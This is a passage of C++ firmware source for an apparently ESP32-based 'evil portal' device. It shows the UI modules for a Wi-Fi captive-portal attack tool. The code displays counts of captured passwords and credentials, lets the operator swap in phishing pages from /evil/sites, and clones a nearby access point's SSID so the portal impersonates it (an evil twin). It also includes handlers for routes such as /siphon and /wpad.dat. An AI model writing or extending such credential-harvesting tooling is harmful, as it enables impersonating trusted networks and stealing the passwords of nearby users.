      d.clear(color::Black);
      // Navy title bar (same style as the Start screen) across all 3 monitor pages.
      d.fillRect(0, 0, d.width(), lay::px(d, 14), color::Navy);
      d.setText(color::Green, color::Navy, lay::body(d));
      if (mpage_ == 1) { snprintf(l, sizeof(l), "Monitor - MACs (%d)", nMacs_); d.text(lay::px(d, 4), lay::px(d, 3), l); }
      else             d.text(lay::px(d, 4), lay::px(d, 3), mpage_ == 0 ? "Monitor Status" : "Monitor - System");
      d.setText(theme().menuTextUnfoc, color::Black, lay::title(d));
      if (mpage_ == 0) {                        // V1 displayMonitorPage1
        snprintf(l, sizeof(l), "Clients: %d", sta);     d.text(lay::px(d, 5), lay::px(d, 15), l);
        snprintf(l, sizeof(l), "Passwords: %d", countCreds()); d.text(lay::px(d, 5), lay::px(d, 30), l);
        d.text(lay::px(d, 5), lay::px(d, 45), uifit::clampX(d, "SSID: " + g_ssid, lay::px(d, 5)).c_str());
        d.text(lay::px(d, 5), lay::px(d, 60), "Portal: On");
        d.text(lay::px(d, 5), lay::px(d, 75), uifit::clampX(d, "Page: " + portalName(), lay::px(d, 5)).c_str());
        bool conn = WiFi.localIP().toString() != "0.0.0.0";
        d.text(lay::px(d, 5), lay::px(d, 90), conn ? "Connected : Y" : "Connected : N");
        d.text(lay::px(d, 5), lay::px(d, 105), ("IP : " + (conn ? WiFi.localIP().toString() : String("           "))).c_str());
      } else if (mpage_ == 1) {                 // V1 displayMonitorPage2: scrollable MACs (header now in the bar)
        for (int i = 0; i < 9; ++i) {           // maxVisible = 9
          int idx = topIndex_ + i; if (idx >= nMacs_) break;
          d.text(lay::px(d, 10), lay::px(d, 15) + i * d.fontHeight(), macs_[idx].c_str());  // V1 12px pitch == size-1.5 fontHeight
        }
        if (ticker_.length() && millis() < tickerUntil_)
          d.text(lay::px(d, 5), d.height() - lay::px(d, 11), ticker_.c_str());
      } else {                                  // V1 displayMonitorPage3
        float stk = uxTaskGetStackHighWaterMark(NULL) * 4 / 1024.0f;
        snprintf(l, sizeof(l), "Stack left: %.2f Kb", stk);               d.text(lay::px(d, 2), lay::px(d, 15), l);
        snprintf(l, sizeof(l), "RAM: %u Ko", (unsigned)(ESP.getFreeHeap() / 1024)); d.text(lay::px(d, 2), lay::px(d, 30), l);
        // V1 also shows "Battery: X%"; needs a device-agnostic battery accessor
        // in core (see shared_needs), not available to this module, so omitted.
      }
      d.flush();
      return;
    }
    // Start screen (V2 resident card; V1's waitAndReturnToMenu is a consequence of
    // the non-resident model, kept per V2 architecture).
    d.clear(color::Black);
    d.fillRect(0, 0, d.width(), lay::px(d, 14), color::Navy);
    d.setText(color::Green, color::Navy, lay::body(d)); d.text(lay::px(d, 4), lay::px(d, 3), "Captive Portal");
    d.setText(color::White, color::Black, lay::title(d));
    d.text(lay::px(d, 5), lay::px(d, 22), uifit::clampX(d, "SSID: " + g_ssid, lay::px(d, 5)).c_str());
    d.text(lay::px(d, 5), lay::px(d, 40), uifit::clampX(d, "Site: " + portalName(), lay::px(d, 5)).c_str());
    snprintf(l, sizeof(l), "Clients: %d", sta); d.text(lay::px(d, 5), lay::px(d, 58), l);
    snprintf(l, sizeof(l), "Creds  : %lu", (unsigned long)g_creds); d.text(lay::px(d, 5), lay::px(d, 76), l);
    d.setText(color::Gray, color::Black, lay::body(d));
    d.text(lay::px(d, 5), d.height() - lay::px(d, 12), "192.168.4.1   ` stop");
    d.flush();
  }
  uint32_t lastDraw_ = 0;
  int      mpage_ = 0;        // Monitor page 0..2
  // Page 2 (MAC list) scroll + join/leave ticker state.
  int      topIndex_ = 0;
  bool     page2Init_ = true;
  uint32_t lastRefresh_ = 0;
  int      nMacs_ = 0, prevCount_ = 0;
  String   macs_[MAC_MAX], prevMacs_[MAC_MAX];
  String   ticker_;
  uint32_t tickerUntil_ = 0;
};

// --- Change Portal (V1 changePortal: pick a /evil/sites/*.html) ---
class ChangePortalModule : public Module {
 public:
  const char* name() const override { return "Change Portal"; }
  uint32_t    caps() const override { return CAP_SD; }
  bool enter(Context& ctx) override {
    files_.clear();
    fs::File dir = storage().open("/evil/sites", "r");
    if (dir && dir.isDirectory()) {
      for (fs::File f = dir.openNextFile(); f; f = dir.openNextFile()) {
        String n = f.name();
        if (n.endsWith(".html") && files_.size() < 40)
          files_.push_back(String("/evil/sites/") + (n.startsWith("/") ? n.substring(n.lastIndexOf('/') + 1) : n));
        f.close();
      }
    }
    if (dir) dir.close();
    // V1 changePortal (ino:7114): portalFileIndex is a global preserved across
    // invocations, clamped only when out of range.
    sel_ = portalCursor();
    if (sel_ < 0 || sel_ >= (int)files_.size()) sel_ = 0;
    dirty_ = true;
    return true;
  }
  Tick loop(Context& ctx) override {
    // V1 waitAndReturnToMenu: result screen held a fixed ~1500ms, NO key handling,
    // then auto-returns to the menu. Used for both the selected and empty paths.
    if (done_) return (millis() - doneT_ > 1500) ? Tick::DONE : Tick::CONTINUE;
    if (ctx.nav == Nav::BACK) return Tick::DONE;
    if (files_.empty()) {
      if (dirty_) { portal_detail::resultScreen(ctx.display, "No portals in /evil/sites"); dirty_ = false; done_ = true; doneT_ = millis(); }
      return Tick::CONTINUE;
    }
    if (ctx.nav == Nav::UP)   { sel_ = (sel_ - 1 + files_.size()) % files_.size(); portalCursor() = sel_; dirty_ = true; }
    if (ctx.nav == Nav::DOWN) { sel_ = (sel_ + 1) % files_.size(); portalCursor() = sel_; dirty_ = true; }
    if (ctx.nav == Nav::RIGHT || ctx.key == 'p' || ctx.key == 'P') {   // live preview of the real page
      if (board().input) renderHtmlPreview(ctx.display, *board().input, files_[sel_].c_str());
      dirty_ = true; return Tick::CONTINUE;
    }
    if (ctx.nav == Nav::SELECT) {
      storage().cfgSetStr(portal_cfg::KEY_SITE, files_[sel_]);
      // V1 changePortal sets the LIVE global: a running portal serves the new page on the next
      // request (refresh). Saving only the config left the old page up until a portal restart.
      portal_run_detail::g_portalPath = files_[sel_];
      String nm = files_[sel_]; nm = nm.substring(nm.lastIndexOf('/') + 1);
      String disp = nm; if (disp.endsWith(".html")) disp = disp.substring(0, disp.length() - 5);  // on-screen name without .html
      // V1 changePortal (ino:7164-7166): Serial banner on selection.
      Serial.println(F("-------------------"));
      Serial.println(nm + " portal selected.");
      Serial.println(F("-------------------"));
      portal_detail::resultScreen(ctx.display, disp + " selected");
      dirty_ = false; done_ = true; doneT_ = millis(); return Tick::CONTINUE;
    }
    if (dirty_) { draw(ctx.display); dirty_ = false; }
    return Tick::CONTINUE;
  }
 private:
  // V1 portalFileIndex global: one persistent cursor shared across invocations.
  static int& portalCursor() { static int s = 0; return s; }
  void draw(Display& d) {
    if (files_.empty()) { portal_detail::resultScreen(d, "No portals in /evil/sites"); return; }
    int sel = sel_; if (sel < 0) sel = 0; if (sel >= (int)files_.size()) sel = (int)files_.size() - 1;
    evil::drawCardList(d, "Change Portal", (int)files_.size(), sel,
      [this](int i) { String n = files_[i]; int s = n.lastIndexOf('/'); if (s >= 0) n = n.substring(s + 1);
                      if (n.endsWith(".html")) n = n.substring(0, n.length() - 5); return n; });
  }

  std::vector<String> files_;
  int sel_ = 0; bool dirty_ = true, done_ = false;
  uint32_t doneT_ = 0;
};

// --- Clone & Details (scan, pick an AP, store its SSID as the portal SSID) ---
class CloneDetailsModule : public Module {
 public:
  const char* name() const override { return "Clone & Details"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  uint16_t    heapBudgetK() const override { return 40; }
  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI); WiFi.disconnect();
    // V1 shares one ssidList: reuse the boot scan unless the store is empty.
    if (netStore().empty()) {
      ctx.display.clear(color::Black);
      ctx.display.setText(color::White, color::Black, lay::body(ctx.display));
      ctx.display.text(lay::px(ctx.display, 12), ctx.display.height() / 2, "Scan in progress... ");
      ctx.display.flush();
      netStore().populateFromScan(WiFi.scanNetworks());
    }
    fillFromStore();
    sel_ = 0; dirty_ = true; cloned_ = false;
    return true;
  }
  // V1 showWifiDetails(): NO list screen. Enter directly into a per-network detail
  // view and cycle networks with ',' (LEFT) / '/' (RIGHT); ENTER clones + returns
  // to the menu with a "<ssid> Cloned..." notice; BACKSPACE returns to the menu.
  Tick loop(Context& ctx) override {
    // V1 clone -> waitAndReturnToMenu("<ssid> Cloned..."): fixed ~1500ms, no keys.
    if (cloned_) return (millis() - clonedT_ > 1500) ? Tick::DONE : Tick::CONTINUE;
    if (ctx.nav == Nav::BACK) return Tick::DONE;
    if (n_ == 0) { if (dirty_) { drawEmpty(ctx.display); dirty_ = false; } return Tick::CONTINUE; }
    // LEFT/RIGHT cycle the network to clone; UP/DOWN do the same so the 2-button StickS3
    // (no LEFT/RIGHT) isn't stuck on the first AP. SELECT clones the selected one.
    if (ctx.nav == Nav::LEFT  || ctx.nav == Nav::UP)   { sel_ = (sel_ - 1 + n_) % n_; dirty_ = true; }
    if (ctx.nav == Nav::RIGHT || ctx.nav == Nav::DOWN) { sel_ = (sel_ + 1) % n_;     dirty_ = true; }
    if (ctx.nav == Nav::SELECT) {
      storage().cfgSetStr(portal_cfg::KEY_PORTAL_SSID, ssid_[sel_]);             // V1 cloneSSIDForCaptivePortal
      String msg = ssid_[sel_] + " Cloned...";
      ctx.display.clear(color::Black);
      ctx.display.setText(theme().menuTextUnfoc, color::Black, lay::title(ctx.display));
      int tw = ctx.display.textWidth(msg.c_str()), fh = ctx.display.fontHeight();
      ctx.display.text((ctx.display.width() - tw) / 2, (ctx.display.height() - fh) / 2, msg.c_str());
      ctx.display.flush();
      cloned_ = true; clonedT_ = millis(); return Tick::CONTINUE;
    }
    if (dirty_) { drawDetail(ctx.display); dirty_ = false; }
    return Tick::CONTINUE;
  }
  void exit(Context& ctx) override { (void)ctx; WiFi.scanDelete(); radio().release(); }
 private:
  // V1 getWifiSecurity(): full names for the wifi_auth_mode_t.
  static const char* secStr(uint8_t e) {
    switch (e) {
      case WIFI_AUTH_OPEN:            return "Open";
      case WIFI_AUTH_WEP:             return "WEP";
      case WIFI_AUTH_WPA_PSK:         return "WPA_PSK";
      case WIFI_AUTH_WPA2_PSK:        return "WPA2_PSK";
      case WIFI_AUTH_WPA_WPA2_PSK:    return "WPA_WPA2_PSK";
      case WIFI_AUTH_WPA2_ENTERPRISE: return "WPA2_ENTERPRISE";
      default:                        return "Unknown";
    }
  }
  void drawEmpty(Display& d) {
    d.clear(color::Black);
    d.fillRect(0, 0, d.width(), lay::px(d, 14), 0x0841);
    d.drawFastHLine(0, lay::px(d, 14), d.width(), color::Orange);
    d.setText(color::Orange, 0x0841, lay::body(d)); d.text(lay::px(d, 3), lay::px(d, 3), "CLONE & DETAILS");
    d.setText(theme().menuTextUnfoc, color::Black, lay::title(d));
    d.text(lay::px(d, 5), lay::px(d, 45), "No networks");
    d.flush();
  }
  void fillFromStore() {
    n_ = netStore().count(); if (n_ > 30) n_ = 30;
    for (int i = 0; i < n_; ++i) { const NetEntry& e = netStore().at(i);
      ssid_[i] = e.ssid; rssi_[i] = e.rssi; chan_[i] = (uint8_t)e.channel;
      enc_[i] = e.enc; memcpy(bssid_[i], e.bssid, 6); }
  }
  // V1 showWifiDetails layout: size 1.5, x=0, no header bar; SSID@y2, Channel@y22,
  // Security@y38, Signal@y54, MAC@y70; footer "<"@(20,110) "ENTER:Clone"@(80,110)
  // ">"@(width-20,110).
  void drawDetail(Display& d) {
    d.clear(color::Black);
    // Module title bar (V2 UI consistency); body shifted below it, footer anchored near the bottom.
    d.fillRect(0, 0, d.width(), lay::px(d, 14), 0x0841);
    d.drawFastHLine(0, lay::px(d, 14), d.width(), color::Orange);
    d.setText(color::Orange, 0x0841, lay::body(d)); d.text(lay::px(d, 3), lay::px(d, 3), "CLONE & DETAILS");
    d.setText(theme().menuTextUnfoc, color::Black, lay::title(d));
    char l[48];
    int32_t rssi = rssi_[sel_];
    d.text(0, lay::px(d, 18), uifit::clampX(d, "SSID:" + (ssid_[sel_].length() ? ssid_[sel_] : String("N/A")), 0).c_str());
    d.text(0, lay::px(d, 38), ("Channel:" + (chan_[sel_] > 0 ? String(chan_[sel_]) : String("N/A"))).c_str());
    d.text(0, lay::px(d, 54), uifit::clampX(d, String("Security:") + secStr(enc_[sel_]), 0).c_str());
    d.text(0, lay::px(d, 70), ("Signal:" + (rssi != 0 ? String(rssi) + " dBm" : String("N/A"))).c_str());
    const uint8_t* b = bssid_[sel_];
    snprintf(l, sizeof(l), "MAC:%02X:%02X:%02X:%02X:%02X:%02X", b[0], b[1], b[2], b[3], b[4], b[5]);
    d.text(0, lay::px(d, 86), l);
    d.text(lay::px(d, 20), d.height() - lay::px(d, 25), "<");
    d.text(d.width() < 240 ? 40 : lay::px(d, 80), d.height() - lay::px(d, 25), d.width() < 240 ? "Clone" : "ENTER:Clone");   // center label fits between < and > on the Mini
    d.text(d.width() - lay::px(d, 20), d.height() - lay::px(d, 25), ">");
    d.flush();
  }
  int n_ = 0, sel_ = 0; bool dirty_ = true, cloned_ = false; uint32_t clonedT_ = 0;
  String  ssid_[30];
  int32_t rssi_[30] = {};
  uint8_t chan_[30] = {};
  uint8_t enc_[30]  = {};
  uint8_t bssid_[30][6] = {};
};

}  // namespace evil

// ---- V1 portal-parity subsystems, each ported in its own header. Included at GLOBAL scope
// (after namespace evil closes) so each reopens evil::portal_run_detail cleanly and pulls in its
// own backend module (ciw.h / tagtinker.h / dead_drop.h). They define the handlers and the
// register*Routes() forward-declared above, which registerExtraRoutes() calls on both servers. ----
#include "portal_ciw.h"    // /ciw + /api/ciw/*            (wires to wifi/ciw.h)
#include "portal_tt.h"     // /tt + /tt/quagga.min.js + /tt/api/*  (wires to ble/tagtinker.h)
#include "portal_misc.h"   // dead-drop convenience + /siphon + /wpad.dat + /upload-ui
